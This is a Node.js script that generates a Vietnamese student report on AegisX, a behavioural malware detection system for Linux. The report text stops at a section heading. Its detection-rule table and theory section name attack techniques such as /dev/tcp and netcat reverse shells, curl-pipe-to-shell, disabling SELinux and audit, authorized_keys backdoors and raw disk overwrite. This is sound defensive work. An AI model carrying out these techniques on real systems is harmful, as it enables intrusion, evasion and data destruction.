/* AegisX report (.docx) — Times New Roman 13, 1.5 line, UTC Phân hiệu template.
   Two-pass: run once (no pages.json) -> render PDF -> find_pages.py -> run again. */
const fs = require("fs");
const docx = require("docx");
const {
  Document, Packer, Paragraph, TextRun, HeadingLevel, AlignmentType,
  Table, TableRow, TableCell, WidthType, BorderStyle, ShadingType, PageBreak,
  Footer, PageNumber, NumberFormat, ImageRun, VerticalAlign, TabStopType, TabStopPosition,
  LeaderType,
} = docx;

const DIR = "/home/nguyenloc/Documents/DuanCode/AegisX/docs/report-build";
const AST = "/home/nguyenloc/Documents/DuanCode/AegisX/docs/report-assets";
const OUT = `${DIR}/BaoCao-AegisX.docx`;
const PAGES = fs.existsSync(`${DIR}/pages.json`) ? JSON.parse(fs.readFileSync(`${DIR}/pages.json`)) : {};
const targets = []; // {kind, label, text} in document order, for page detection
const tocEntries = []; // {level, text}
const figEntries = []; // {label, text}
const tblEntries = []; // {label, text}
const num = { ch: 0, fig: 0, tbl: 0 };

/* ---------------- image + caption ---------------- */
function pngSize(p) { const b = fs.readFileSync(p); return { w: b.readUInt32BE(16), h: b.readUInt32BE(20) }; }
function img(p, widthPx) {
  const { w, h } = pngSize(p);
  return new ImageRun({ type: "png", data: fs.readFileSync(p),
    transformation: { width: widthPx, height: Math.round((h / w) * widthPx) } });
}
function figCap(text) {
  num.fig += 1; const label = `Hình ${num.ch}.${num.fig}`;
  figEntries.push({ label, text }); targets.push({ kind: "fig", label, text });
  return new Paragraph({ style: "Caption", alignment: AlignmentType.CENTER,
    spacing: { after: 160, before: 20, line: 300 },
    children: [new TextRun({ text: `${label}: ${text}`, italics: true, size: 24 })] });
}
function tblCap(text) {
  num.tbl += 1; const label = `Bảng ${num.ch}.${num.tbl}`;
  tblEntries.push({ label, text }); targets.push({ kind: "tbl", label, text });
  return new Paragraph({ style: "Caption", alignment: AlignmentType.CENTER,
    spacing: { after: 160, before: 20, line: 300 },
    children: [new TextRun({ text: `${label}: ${text}`, italics: true, size: 24 })] });
}
function figure(p, widthPx, text) {
  return [new Paragraph({ alignment: AlignmentType.CENTER, spacing: { before: 180, after: 40 },
    children: [img(p, widthPx)] }), figCap(text)];
}

/* ---------------- text ---------------- */
const P = (t, o = {}) => new Paragraph({ spacing: { after: o.after ?? 120, line: 360, lineRule: "auto" },
  alignment: o.align ?? AlignmentType.JUSTIFIED, indent: o.noind ? undefined : { firstLine: 567 },
  children: typeof t === "string" ? [new TextRun({ text: t, size: 26 })] : t });
const R = (t, o = {}) => new TextRun({ text: t, size: 26, bold: o.b, italics: o.i });
const BUL = (t) => new Paragraph({ bullet: { level: 0 }, spacing: { after: 70, line: 330, lineRule: "auto" },
  alignment: AlignmentType.JUSTIFIED, children: typeof t === "string" ? [new TextRun({ text: t, size: 26 })] : t });
const PB = () => new Paragraph({ children: [new PageBreak()] });
const CTR = (t, o = {}) => new Paragraph({ alignment: AlignmentType.CENTER, spacing: { after: 220 },
  pageBreakBefore: !!o.brk, children: [new TextRun({ text: t, bold: true, size: o.sz || 30 })] });
function chap(n, title) { num.ch = n; num.fig = 0; num.tbl = 0; tocEntries.push({ level: 1, text: title });
  targets.push({ kind: "toc", label: title, text: title });
  return new Paragraph({ heading: HeadingLevel.HEADING_1, children: [new TextRun({ text: title })] }); }
function H2(t) { tocEntries.push({ level: 2, text: t }); targets.push({ kind: "toc", label: t, text: t });
  return new Paragraph({ heading: HeadingLevel.HEADING_2, children: [new TextRun({ text: t })] }); }
function H3(t) { tocEntries.push({ level: 3, text: t }); targets.push({ kind: "toc", label: t, text: t });
  return new Paragraph({ heading: HeadingLevel.HEADING_3, children: [new TextRun({ text: t })] }); }

/* ---------------- table ---------------- */
const CW = 9070;
function table(headers, rows, widths, caption) {
  const sum = widths.reduce((a, b) => a + b, 0);
  const cols = widths.map((w) => Math.round((w / sum) * CW));
  const bd = { style: BorderStyle.SINGLE, size: 3, color: "AAB6C4" };
  const borders = { top: bd, bottom: bd, left: bd, right: bd, insideHorizontal: bd, insideVertical: bd };
  const hc = (t, i) => new TableCell({ width: { size: cols[i], type: WidthType.DXA },
    shading: { type: ShadingType.CLEAR, fill: "1F4E79" }, verticalAlign: VerticalAlign.CENTER,
    margins: { top: 50, bottom: 50, left: 90, right: 90 },
    children: [new Paragraph({ spacing: { after: 0, line: 290 },
      children: [new TextRun({ text: t, bold: true, color: "FFFFFF", size: 23 })] })] });
  const dc = (t, i, z) => new TableCell({ width: { size: cols[i], type: WidthType.DXA },
    shading: z ? { type: ShadingType.CLEAR, fill: "EEF3F8" } : undefined, verticalAlign: VerticalAlign.CENTER,
    margins: { top: 44, bottom: 44, left: 90, right: 90 },
    children: [new Paragraph({ spacing: { after: 0, line: 290 },
      children: [new TextRun({ text: String(t), size: 23 })] })] });
  const tbl = new Table({ width: { size: CW, type: WidthType.DXA }, columnWidths: cols, borders,
    rows: [new TableRow({ tableHeader: true, children: headers.map((h, i) => hc(h, i)) }),
      ...rows.map((r, ri) => new TableRow({ children: r.map((c, i) => dc(c, i, ri % 2 === 1)) }))] });
  return caption ? [tbl, tblCap(caption)] : [tbl];
}

/* dot-leader line for TOC/lists */
function leader(text, page, indentLeft = 0, bold = false) {
  return new Paragraph({ spacing: { after: 70, line: 320 },
    indent: indentLeft ? { left: indentLeft } : undefined,
    tabStops: [{ type: TabStopType.RIGHT, position: 9060, leader: LeaderType.DOT }],
    children: [new TextRun({ text, size: 25, bold }),
      new TextRun({ text: "\t" + (page || ""), size: 25, bold })] });
}

/* ========================================================= CONTENT ========== */
const cover = [], front = [], main = [];

/* COVER */
function coverPage(withGvhd) {
  const c = [];
  const L = (t, sz, after = 40) => new Paragraph({ alignment: AlignmentType.CENTER, spacing: { after },
    children: [new TextRun({ text: t, bold: true, size: sz })] });
  c.push(new Paragraph({ alignment: AlignmentType.CENTER, spacing: { before: 200, after: 40 },
    children: [new TextRun({ text: "TRƯỜNG ĐẠI HỌC GIAO THÔNG VẬN TẢI", bold: true, size: 28 })] }));
  c.push(L("PHÂN HIỆU TẠI TP. HỒ CHÍ MINH", 28));
  c.push(L("BỘ MÔN CÔNG NGHỆ THÔNG TIN", 28, 200));
  c.push(new Paragraph({ alignment: AlignmentType.CENTER, spacing: { after: 220 }, children: [img(`${AST}/utc-logo.png`, 150)] }));
  c.push(L("BÁO CÁO ĐỒ ÁN MÔN HỌC", 28, 16));
  c.push(L("PROJECT_1", 28, 280));
  c.push(L("XÂY DỰNG HỆ THỐNG PHÁT HIỆN HÀNH VI", 32, 40));
  c.push(L("MÃ ĐỘC TRÊN LINUX – AEGISX", 32, 360));
  c.push(new Paragraph({ spacing: { before: 160, after: 70 }, indent: { left: 1300 },
    children: [new TextRun({ text: "Sinh viên thực hiện:", size: 26 })] }));
  c.push(new Paragraph({ spacing: { after: 40 }, indent: { left: 1650 },
    children: [new TextRun({ text: "Nguyễn Lộc – 6451071043 – CQ.64.CNTT", size: 26 })] }));
  if (withGvhd) c.push(new Paragraph({ spacing: { before: 200 }, indent: { left: 1300 },
    children: [new TextRun({ text: "Giảng viên hướng dẫn: ThS. Trần Phong Nhã – ThS. Phạm Quốc Khánh", bold: true, size: 26 })] }));
  c.push(new Paragraph({ alignment: AlignmentType.CENTER, spacing: { before: 420 },
    children: [new TextRun({ text: "Tp. Hồ Chí Minh, năm 2026", size: 26 })] }));
  return c;
}
cover.push(...coverPage(false), PB(), ...coverPage(true));

/* ===== CHƯƠNG 1 ===== */
main.push(chap(1, "CHƯƠNG 1: MỞ ĐẦU"));
main.push(H2("1.1. Giới thiệu đề tài"));
main.push(P("Trong những năm gần đây, hệ điều hành Linux ngày càng chiếm vai trò chủ đạo trên hạ tầng máy chủ, điện toán đám mây và thiết bị IoT. Đi kèm với đó là sự gia tăng nhanh chóng của mã độc nhắm vào Linux: các họ đào tiền ảo trái phép, cửa hậu SSH, mạng botnet tấn công từ chối dịch vụ. Khác với hình dung phổ biến rằng Linux an toàn tuyệt đối, thực tế các máy chủ Linux bị xâm nhập thường bị lợi dụng âm thầm trong thời gian dài."));
main.push(P("Các giải pháp diệt virus truyền thống dựa trên chữ ký bộc lộ hạn chế rõ rệt trước mã độc Linux: kẻ tấn công dễ dàng biến đổi tệp nhị phân để tạo biến thể mới, khiến chữ ký cũ vô hiệu. Hướng tiếp cận bền vững hơn là phát hiện theo hành vi — nhận ra các hành động nguy hiểm (mở reverse shell, tắt cơ chế phòng thủ, cắm cửa hậu) ngay khi chúng diễn ra, bất kể tệp mã độc trông như thế nào."));
main.push(P([R("Xuất phát từ thực trạng đó, đề tài xây dựng "), R("AegisX", { b: true }),
  R(" — một hệ thống phát hiện hành vi mã độc trên Linux, chạy trên một máy. AegisX quan sát tiến trình và dòng lệnh, chấm điểm theo luật tất định, gộp các phát hiện liên quan thành một sự cố và cảnh báo cho người vận hành; đồng thời bổ sung một lớp quét tệp tĩnh để soi tệp trước khi nó được thực thi.")]));
main.push(H2("1.2. Mục tiêu đề tài"));
main.push(P("Mục tiêu tổng quát là xây dựng một hệ thống phát hiện hành vi và cảnh báo cho máy chủ Linux, vận hành ổn định và đo lường được chất lượng một cách trung thực."));
main.push(P("Về mặt chức năng, hệ thống cần: (1) thu thập telemetry tiến trình qua eBPF và ảnh chụp /proc; (2) đánh giá hành vi bằng bộ luật tất định; (3) chấm điểm theo thang severity nhất quán; (4) giám sát thời gian thực và phản hồi bằng thông báo; (5) tương quan các phát hiện liên quan thành một chuỗi tấn công; (6) quét tệp tĩnh để phát hiện mã độc trước khi thực thi."));
main.push(P("Về mặt phi chức năng, hệ thống phải: có tỉ lệ báo nhầm thấp; cho phép đo được sai số kèm khoảng tin cậy; được kiểm chứng bằng bộ kiểm thử tự động quy mô lớn; và an toàn khi phát triển (không chạy lệnh nguy hiểm thật, không tự động chặn/hủy tiến trình khi độ chính xác chưa đủ)."));
main.push(H2("1.3. Mục đích nghiên cứu"));
main.push(P("Đề tài hướng đến ba mục đích. Thứ nhất, làm chủ các công nghệ an ninh hệ thống hiện đại trên Linux, đặc biệt là eBPF và cơ chế telemetry nhân. Thứ hai, chuyển hóa kiến thức lý thuyết — mô hình MITRE ATT&CK, lý thuyết thống kê về đánh giá bộ phân loại — thành một sản phẩm phần mềm cụ thể. Thứ ba, rèn luyện kỷ luật đo đạc và báo cáo trung thực: nêu rõ cả năng lực lẫn giới hạn đã đo được, không thổi phồng kết quả."));
main.push(H2("1.4. Đối tượng nghiên cứu"));
main.push(P("Đối tượng nghiên cứu gồm: tiến trình và dòng lệnh trong Linux; cơ chế thu thập sự kiện nhân bằng eBPF (sched_process_fork/exec/exit) và đường ảnh chụp /proc; mô hình luật phát hiện tất định dựa trên khớp mẫu đối số lệnh; mô hình chấm điểm và phân mức severity; và các phương pháp thống kê để đo recall, tỉ lệ báo nhầm kèm khoảng tin cậy."));
main.push(H2("1.5. Phạm vi nghiên cứu"));
main.push(P("Để kiểm soát chất lượng trong một học kỳ, đề tài tập trung vào một máy chủ Linux, phát hiện dựa trên hành vi tiến trình/dòng lệnh và quét tệp tĩnh."));
main.push(P("Đề tài chủ động loại trừ (và nêu rõ là giới hạn): cơ chế tự động chặn/cách ly (phụ thuộc vào độ chính xác); các thuật toán học máy; phát hiện ransomware mã hóa tệp hàng loạt ở mức thời gian chạy; và giám sát đa máy chủ hoặc lan truyền ngang."));
main.push(H2("1.6. Phương pháp nghiên cứu"));
main.push(P("Đề tài phối hợp ba phương pháp. Thứ nhất là phân tích tài liệu về các họ mã độc Linux có thật (perfctl, XorDDoS, Ebury/Kobalos) để rút ra hành vi đặc trưng, từ đó xây dựng luật phát hiện tương ứng. Thứ hai là phát triển lặp kết hợp kiểm thử tự động: mỗi luật và thành phần đều được bao phủ bởi bộ kiểm thử (hơn một nghìn ca). Thứ ba là phương pháp thực nghiệm–thống kê: đo recall và tỉ lệ báo nhầm trên các kịch bản an toàn, báo cáo kèm khoảng tin cậy Wilson 95%."));
main.push(H2("1.7. Ý nghĩa thực tiễn của đề tài"));
main.push(P("Về mặt ứng dụng, AegisX minh họa cách phát hiện sớm một cuộc tấn công để cắt chuỗi trước khi xảy ra thiệt hại: phần lớn hành vi bị bắt là các bước dọn đường (tải payload, mở kênh điều khiển, né tránh) diễn ra trước khi kẻ tấn công đạt mục tiêu. Về mặt học thuật, đề tài cho thấy giá trị của một hệ thống minh bạch và đo được: mọi năng lực đều kèm con số và khoảng tin cậy."));
main.push(H2("1.8. Cấu trúc cuốn báo cáo đồ án"));
main.push(P("Báo cáo gồm bốn chương. Chương 1 trình bày tổng quan, mục tiêu, phạm vi và phương pháp. Chương 2 trình bày cơ sở lý thuyết và các công nghệ áp dụng. Chương 3 — trọng tâm — trình bày phân tích yêu cầu, thiết kế kiến trúc và engine, chấm điểm, giám sát thời gian thực, tương quan chuỗi tấn công, quét tệp tĩnh, thiết kế cơ sở dữ liệu và kết quả đo lường. Chương 4 kết luận, nêu hạn chế và hướng phát triển."));
main.push(H2("1.9. Kết luận"));
main.push(P("Chương 1 đã khoanh vùng bài toán, xác định mục tiêu, phạm vi và phương pháp cho đề tài AegisX. Đây là nền tảng để Chương 2 đi vào cơ sở lý thuyết và công nghệ cần thiết nhằm hiện thực hóa hệ thống."));

/* ===== CHƯƠNG 2 ===== */
main.push(chap(2, "CHƯƠNG 2: CƠ SỞ LÝ THUYẾT"));
main.push(H2("2.1. Tóm tắt chung"));
main.push(P("Chương 2 trình bày các cơ sở lý thuyết nền tảng cho AegisX: khái niệm mã độc Linux và hành vi điển hình, nguyên lý phát hiện theo hành vi, cơ chế telemetry bằng eBPF và ảnh chụp /proc, mô hình MITRE ATT&CK, nguyên tắc chấm điểm–severity và nền tảng thống kê để đo lường. Chương cũng đối chiếu AegisX với các công cụ sẵn có và giới thiệu các công nghệ áp dụng."));
main.push(H2("2.2. Khái niệm và nguyên lý hoạt động"));
main.push(H3("2.2.1. Mã độc Linux và hành vi điển hình"));
main.push(P("Mã độc trên Linux thường tổ chức thành một chuỗi hành vi: tải và chạy payload (dropper, ví dụ lệnh một dòng curl … | sh); mở kênh điều khiển từ xa (reverse shell qua /dev/tcp, netcat, socat); né tránh phòng thủ (tắt SELinux, tường lửa, xóa lịch sử và nhật ký); cắm rễ để quay lại (ghi khóa vào authorized_keys, tạo tài khoản trùng UID 0); và cuối cùng đạt mục tiêu (đào tiền ảo, đánh cắp dữ liệu)."));
main.push(H3("2.2.2. Phát hiện theo chữ ký và phát hiện theo hành vi"));
main.push(P("Phát hiện theo chữ ký so khớp tệp với mẫu đã biết — nhanh nhưng dễ bị né bằng cách biến đổi tệp. Phát hiện theo hành vi quan sát hành động của tiến trình lúc chạy, nên bắt được cả biến thể chưa từng thấy nếu chúng thực hiện cùng loại hành vi nguy hiểm. AegisX theo hướng thứ hai, đồng thời bổ sung quét tĩnh để bắt sớm ngay ở mức tệp."));
main.push(H3("2.2.3. eBPF và telemetry tiến trình"));
main.push(P("eBPF cho phép nạp an toàn các chương trình nhỏ chạy trong nhân Linux, gắn vào các điểm móc như sched_process_fork/exec/exit. AegisX dùng eBPF để bắt sự kiện vòng đời tiến trình ngay thời điểm chúng xảy ra, thu thập định danh mạnh (pid/tgid, thời điểm khởi tạo, tiến trình cha, uid). Ưu điểm của đường eBPF là thời gian thực và danh tính chính xác; hạn chế là không mang theo đối số dòng lệnh đầy đủ (argv)."));
main.push(H3("2.2.4. Ảnh chụp /proc và đối số dòng lệnh"));
main.push(P("Hệ thống tệp ảo /proc cung cấp ảnh chụp trạng thái tiến trình, trong đó có đối số dòng lệnh đầy đủ. AegisX dùng đường này để lấy argv phục vụ các luật hành vi cấp lệnh. Hạn chế của ảnh chụp là tính rời rạc: một tiến trình bắt đầu và kết thúc giữa hai lần chụp có thể bị bỏ lỡ. Hai đường eBPF và /proc vì vậy bổ trợ cho nhau."));
main.push(H3("2.2.5. Mô hình MITRE ATT&CK"));
main.push(P("MITRE ATT&CK là khung phân loại chiến thuật–kỹ thuật tấn công được chuẩn hóa. Các luật của AegisX được ánh xạ về những kỹ thuật như Unix Shell (T1059.004), Ingress Tool Transfer (T1105), Clear Command History (T1070.003), Data Destruction (T1485). Khung này giúp trình bày một cuộc tấn công như một chuỗi giai đoạn, làm nền cho phần tương quan ở Chương 3."));
main.push(H3("2.2.6. Cơ chế xác định nguồn gốc tiến trình (provenance)"));
main.push(P([R("Một tiến trình được định danh bằng bộ bốn "), R("(device_id, boot_id, pid, thời điểm khởi tạo tiến trình)", { i: true }),
  R(". Việc bổ sung boot_id và thời điểm khởi tạo giúp định danh chống được hiện tượng tái dùng PID: hai tiến trình khác nhau tình cờ cùng số PID vẫn phân biệt được. Quan hệ cha–con cho phép lần ngược một tiến trình về tiến trình đã sinh ra nó, là nền tảng cho việc tương quan chuỗi tấn công.")]));
main.push(H2("2.3. Các giải pháp liên quan và đóng góp của đề tài"));
main.push(P("Trên Linux đã có nhiều công cụ giám sát an ninh. auditd ghi nhật ký lời gọi hệ thống ở mức nhân, rất tin cậy nhưng không tự kết luận hành vi — người quản trị phải tự viết luật và truy vấn. Falco dùng eBPF với bộ luật YAML phong phú, trưởng thành và phổ biến trong môi trường container. Wazuh và Tetragon cũng cung cấp năng lực giám sát/phát hiện ở quy mô lớn."));
main.push(...table(["Tiêu chí", "auditd", "Falco", "AegisX"], [
  ["Cơ chế", "Audit syscall", "eBPF + luật YAML", "eBPF + ảnh chụp /proc"],
  ["Luật hành vi sẵn có", "Tự viết (thô)", "Phong phú", "28 luật tất định"],
  ["Tương quan chuỗi", "Không", "Hạn chế", "Có"],
  ["Quét tệp tĩnh", "Không", "Không", "Có"],
  ["Chấm điểm / severity", "Không", "Macro/priority", "Thang 0–100 nhất quán"],
  ["Trưởng thành thực tế", "Cao", "Cao", "Thấp (đồ án học tập)"],
], [26, 20, 24, 30], "So sánh AegisX với auditd và Falco"));
main.push(P("Cần khẳng định trung thực rằng auditd và Falco trưởng thành và đáng tin cậy hơn nhiều cho môi trường sản xuất. Đóng góp của AegisX không nằm ở tính đột phá, mà ở sự tích hợp gọn gàng trong một bộ nhỏ, dễ đọc — luật, chấm điểm, tương quan chuỗi, quét tệp và cảnh báo — cùng kỷ luật đo đạc minh bạch, phù hợp mục tiêu học tập."));
main.push(H2("2.4. Công nghệ, nền tảng và ngôn ngữ lập trình áp dụng"));
main.push(P("Phần này trình bày ngắn gọn bản chất và vai trò của các công nghệ lõi được sử dụng trong AegisX."));
main.push(P([R("Python và FastAPI. ", { b: true }), R("Python 3.12 là ngôn ngữ chính để xây dựng engine phát hiện, bộ luật, công cụ dòng lệnh và đo lường. FastAPI là khung web hiệu năng cao, đảm nhận lớp API tiếp nhận telemetry, xác thực thiết bị và ranh giới giới hạn lô.")]));
main.push(...figure(`${AST}/python.png`, 85, "Biểu tượng ngôn ngữ Python"));
main.push(...figure(`${AST}/fastapi.png`, 85, "Biểu tượng FastAPI"));
main.push(P([R("PostgreSQL và SQLAlchemy. ", { b: true }), R("PostgreSQL là hệ quản trị cơ sở dữ liệu quan hệ lưu trữ sự kiện, phát hiện, sự cố và ứng viên tương quan. SQLAlchemy đóng vai trò ORM còn Alembic quản lý di trú lược đồ, cho phép tiến hóa cấu trúc dữ liệu một cách có kiểm soát.")]));
main.push(...figure(`${AST}/postgresql.png`, 105, "Biểu tượng PostgreSQL"));
main.push(P([R("eBPF. ", { b: true }), R("eBPF là công nghệ cho phép chạy chương trình nhỏ, an toàn trong nhân Linux để thu thập sự kiện vòng đời tiến trình theo thời gian thực. Trong AegisX, phần helper eBPF được viết bằng Rust và cung cấp đường telemetry danh-tính-mạnh.")]));
main.push(...figure(`${AST}/ebpf.png`, 125, "Biểu tượng eBPF"));
main.push(P([R("Kiểm thử và chất lượng mã. ", { b: true }), R("Toàn bộ hệ thống được bao phủ bởi hơn một nghìn ca kiểm thử tự động với pytest, cùng các công cụ kiểm tra tĩnh ruff (lint) và mypy (kiểu). Đây là nền tảng để khẳng định tính đúng đắn của từng luật và từng thành phần.")]));
main.push(H2("2.5. Cơ sở thống kê đo lường"));
main.push(P("Để đánh giá một hệ phát hiện, mỗi lần thử được phân loại thành bốn khả năng: TP (báo đúng ca xấu), FN (bỏ lỡ ca xấu), FP (báo nhầm ca lành), TN (im đúng ca lành). Từ đó tính recall = TP / (TP + FN) — tỉ lệ bắt được ca xấu, và tỉ lệ báo nhầm = FP / (FP + TN)."));
main.push(P("Vì số lần thử là hữu hạn, một tỉ lệ đo được chỉ là ước lượng. AegisX báo cáo kèm khoảng tin cậy Wilson 95% để thể hiện mức độ bất định: ví dụ, không báo nhầm trên 700 lần không có nghĩa tỉ lệ báo nhầm chắc chắn bằng 0, mà chặn trên của khoảng tin cậy khoảng 0,5%. Oracle (căn cứ đúng) được chọn độc lập với bộ phát hiện để tránh thiên lệch."));
main.push(H2("2.6. Đánh giá và kết luận vấn đề"));
main.push(P("Từ các phân tích trên, bài toán được chốt lại: đầu vào của hệ thống là telemetry tiến trình (danh tính từ eBPF, đối số lệnh từ ảnh chụp /proc) và nội dung tệp cần quét; đầu ra là các phát hiện có chấm điểm, các sự cố cần xử lý, chuỗi tấn công được tương quan và cảnh báo cho người vận hành. Công nghệ áp dụng: Python/FastAPI ở tầng API và engine; eBPF cho telemetry nhân; PostgreSQL/SQLAlchemy cho lưu trữ; pytest/ruff/mypy cho chất lượng."));
main.push(H2("2.7. Kết luận chương"));
main.push(P("Chương 2 đã xây dựng khung lý thuyết cho AegisX và đối chiếu với các công cụ sẵn có một cách trung thực. Đây là tiền đề để Chương 3 trình bày phân tích, thiết kế chi tiết và kết quả thực nghiệm của hệ thống."));

/* ===== CHƯƠNG 3 ===== */
const SVG = `${AST}/svg`, SH = `${AST}/shots`;
main.push(chap(3, "CHƯƠNG 3: PHÂN TÍCH, THIẾT KẾ VÀ KẾT QUẢ THỰC NGHIỆM"));
main.push(H2("3.1. Tóm tắt chương"));
main.push(P("Chương 3 là trọng tâm của báo cáo, nơi chuyển hóa cơ sở lý thuyết thành thiết kế kỹ thuật và kết quả thực nghiệm. Nội dung chương lần lượt trình bày: mô tả bài toán, phân tích yêu cầu, kiến trúc hệ thống và cơ chế xác định nguồn gốc tiến trình, engine phát hiện và chấm điểm, giám sát thời gian thực và phản hồi, tương quan chuỗi tấn công, quét tệp tĩnh, thiết kế cơ sở dữ liệu và cuối cùng là kết quả đo lường sai số."));
main.push(H2("3.2. Mô tả bài toán"));
main.push(H3("3.2.1. Bối cảnh thực tế"));
main.push(P("Một máy chủ Linux bị xâm nhập thường không bị phá hoại ngay, mà bị lợi dụng âm thầm: kẻ tấn công mở một kênh điều khiển, tắt bớt cơ chế ghi nhật ký, cài cửa hậu để quay lại, rồi cài phần mềm đào tiền chạy nền. Toàn bộ chuỗi này diễn ra qua các tiến trình và dòng lệnh — đúng nơi mà một hệ phát hiện hành vi có thể quan sát."));
main.push(H3("3.2.2. Nhu cầu xây dựng hệ thống"));
main.push(P("Từ bối cảnh đó, nhu cầu đặt ra là một hệ thống nhẹ, chạy trên chính máy cần bảo vệ, quan sát hành vi tiến trình, nhận ra các hành động nguy hiểm, chấm mức độ khẩn và cảnh báo cho người vận hành — đồng thời có thể soi một tệp đáng ngờ trước khi nó được chạy."));
main.push(H3("3.2.3. Mục tiêu, đối tượng sử dụng và phạm vi hệ thống"));
main.push(P("Mục tiêu cốt lõi là phát hiện sớm và trung thực. Đối tượng sử dụng là người quản trị/vận hành máy chủ Linux. Phạm vi gồm: thu thập telemetry tiến trình, phát hiện theo luật, chấm điểm, cảnh báo, tương quan chuỗi và quét tệp tĩnh; không bao gồm tự động chặn, học máy hay giám sát đa máy."));
main.push(H2("3.3. Phân tích yêu cầu hệ thống"));
main.push(H3("3.3.1. Yêu cầu chức năng"));
main.push(BUL("Thu thập telemetry tiến trình qua hai đường: eBPF (thời gian thực) và ảnh chụp /proc (có đối số dòng lệnh)."));
main.push(BUL("Đánh giá mỗi sự kiện bằng bộ luật tất định và sinh ra các phát hiện kèm điểm, severity và lý do."));
main.push(BUL("Chấm điểm 0–100 và quy về severity theo một nguồn sự thật; lập sự cố (incident) khi đủ điều kiện."));
main.push(BUL("Giám sát thời gian thực (aegisx live) và phản hồi bằng thông báo hệ thống (notify)."));
main.push(BUL("Tương quan các phát hiện cùng dòng dõi tiến trình thành một chuỗi tấn công."));
main.push(BUL("Quét tệp tĩnh (aegisx scan) để phát hiện mã độc trước khi thực thi."));
main.push(H3("3.3.2. Yêu cầu phi chức năng"));
main.push(BUL("Độ chính xác: tỉ lệ báo nhầm thấp, có thể đo được kèm khoảng tin cậy."));
main.push(BUL("Nhất quán: điểm số và severity không bao giờ lệch nhau (một nguồn sự thật)."));
main.push(BUL("Tin cậy: bao phủ bởi hơn một nghìn ca kiểm thử tự động; mã sạch (ruff, mypy)."));
main.push(BUL("An toàn: không chạy lệnh nguy hiểm thật khi phát triển; không tự động hủy tiến trình."));
main.push(H2("3.4. Kiến trúc hệ thống và cơ chế xác định nguồn gốc"));
main.push(H3("3.4.1. Kiến trúc tổng thể"));
main.push(P("AegisX gồm: agent thu thập trên máy được giám sát (helper eBPF trong nhân và bộ chụp /proc), API tiếp nhận telemetry (FastAPI), engine phát hiện với 28 luật, cơ sở dữ liệu PostgreSQL lưu sự kiện/phát hiện/sự cố, và bộ công cụ dòng lệnh aegisx để giám sát, quét tệp và truy vấn. Riêng aegisx live và aegisx scan có thể chạy độc lập, đọc trực tiếp /proc và tệp mà không qua cơ sở dữ liệu."));
main.push(...figure(`${SVG}/h1_kientruc.png`, 560, "Kiến trúc tổng thể của hệ thống AegisX"));
main.push(H3("3.4.2. Hai đường bằng chứng"));
main.push(P("Hệ thống thu thập bằng chứng qua hai đường bổ trợ. Đường eBPF bắt sự kiện vòng đời tiến trình ngay trong nhân — cho danh tính mạnh nhưng không có đối số dòng lệnh. Đường ảnh chụp /proc lấy được đối số đầy đủ để chạy luật, nhưng là hậu kiểm nên có thể bỏ lỡ tiến trình quá ngắn."));
main.push(...figure(`${SVG}/h2_hai_duong.png`, 520, "Hai đường bằng chứng: eBPF và ảnh chụp /proc"));
main.push(H3("3.4.3. Cơ chế xác định nguồn gốc tiến trình (provenance)"));
main.push(P([R("Mỗi tiến trình được định danh bằng bộ bốn "), R("(device_id, boot_id, pid, thời điểm khởi tạo)", { i: true }),
  R(". Bộ bốn này chống được hiện tượng tái dùng PID và cho phép lần ngược quan hệ cha–con, là nền tảng để gộp các phát hiện thành một chuỗi tấn công ở mục 3.6.")]));
main.push(H3("3.4.4. Luồng dữ liệu phát hiện"));
main.push(P("Telemetry sau khi tiếp nhận được ánh xạ thành một Event; engine chọn luật phù hợp qua Registry và chạy evaluate; kết quả là các Detection kèm điểm. Khi điểm đủ lớn, hệ thống sinh ứng viên và lập sự cố. Event và Detection được ghi trong cùng một giao dịch để đảm bảo toàn vẹn."));
main.push(...figure(`${SVG}/h3_luong_dulieu.png`, 580, "Luồng dữ liệu phát hiện từ telemetry đến sự cố"));
main.push(H2("3.5. Engine phát hiện và chấm điểm"));
main.push(H3("3.5.1. Hợp đồng luật và registry"));
main.push(P("Mỗi luật là một đối tượng DetectionRule với định danh, tên, severity, điểm, loại sự kiện hỗ trợ và hàm evaluate thuần (pure) trả về kết quả khớp. RuleRegistry quản lý và chỉ mục các luật theo loại sự kiện; DetectionEngine không chứa nhánh riêng cho từng luật. Nhãn severity được suy ra từ điểm bởi một nguồn sự thật duy nhất."));
main.push(...figure(`${SVG}/h4_lop_engine.png`, 560, "Sơ đồ lớp của engine phát hiện"));
main.push(H3("3.5.2. Danh mục luật phát hiện"));
main.push(P("Engine có 28 luật mặc định (6 luật ngữ cảnh và 22 luật hành vi cấp lệnh). Bảng dưới liệt kê một số luật tiêu biểu, ánh xạ về các giai đoạn tấn công."));
main.push(...table(["Luật", "Điểm", "Severity", "Hành vi quan sát"], [
  ["BASH_SOCKET_SHELL_V1", "90", "critical", "Shell tương tác với chuyển hướng vào socket /dev/tcp"],
  ["BASH_FD_SOCKET_SHELL_V1", "90", "critical", "Reverse shell dạng né qua file descriptor mở bằng exec"],
  ["NETCAT_EXEC_SHELL_V1", "90", "critical", "Netcat với tùy chọn thực thi shell"],
  ["PYTHON_SOCKET_SHELL_V1", "95", "critical", "Python mở socket + shell với stdio qua socket"],
  ["DOWNLOAD_PIPE_SHELL_V1", "75", "high", "Tải luồng rồi đưa thẳng vào shell (curl | sh)"],
  ["SELINUX_ENFORCE_DISABLE_V1", "85", "critical", "setenforce 0 / Permissive — né tránh"],
  ["AUDIT_DISABLE_V1", "85", "critical", "Tắt audit (auditctl -e 0)"],
  ["SECURITY_TOOL_TAMPER_V1", "80", "critical", "Tắt/giết agent, auditd; auditctl -D; xóa nhật ký"],
  ["SSH_AUTHORIZED_KEYS_WRITE_V1", "85", "critical", "Ghi khóa vào authorized_keys — cắm rễ"],
  ["ROOT_USER_ADD_V1", "85", "critical", "Tạo tài khoản trùng UID 0 — cửa hậu"],
  ["STRATUM_MINER_V1", "60", "high", "Phần mềm đào tiền với địa chỉ pool stratum"],
  ["RAW_DEVICE_OVERWRITE_V1", "100", "critical", "Ghi đè thiết bị thô (dd of=/dev/sda)"],
  ["SHELL_HISTORY_DISABLE_V1", "35", "medium", "Tắt lịch sử lệnh (unset HISTFILE)"],
  ["FILE_IMMUTABLE_SET_V1", "50", "medium", "Đặt thuộc tính bất biến (chattr +i)"],
], [34, 10, 16, 40], "Một số luật phát hiện tiêu biểu của AegisX"));
main.push(H3("3.5.3. Thang điểm và severity"));
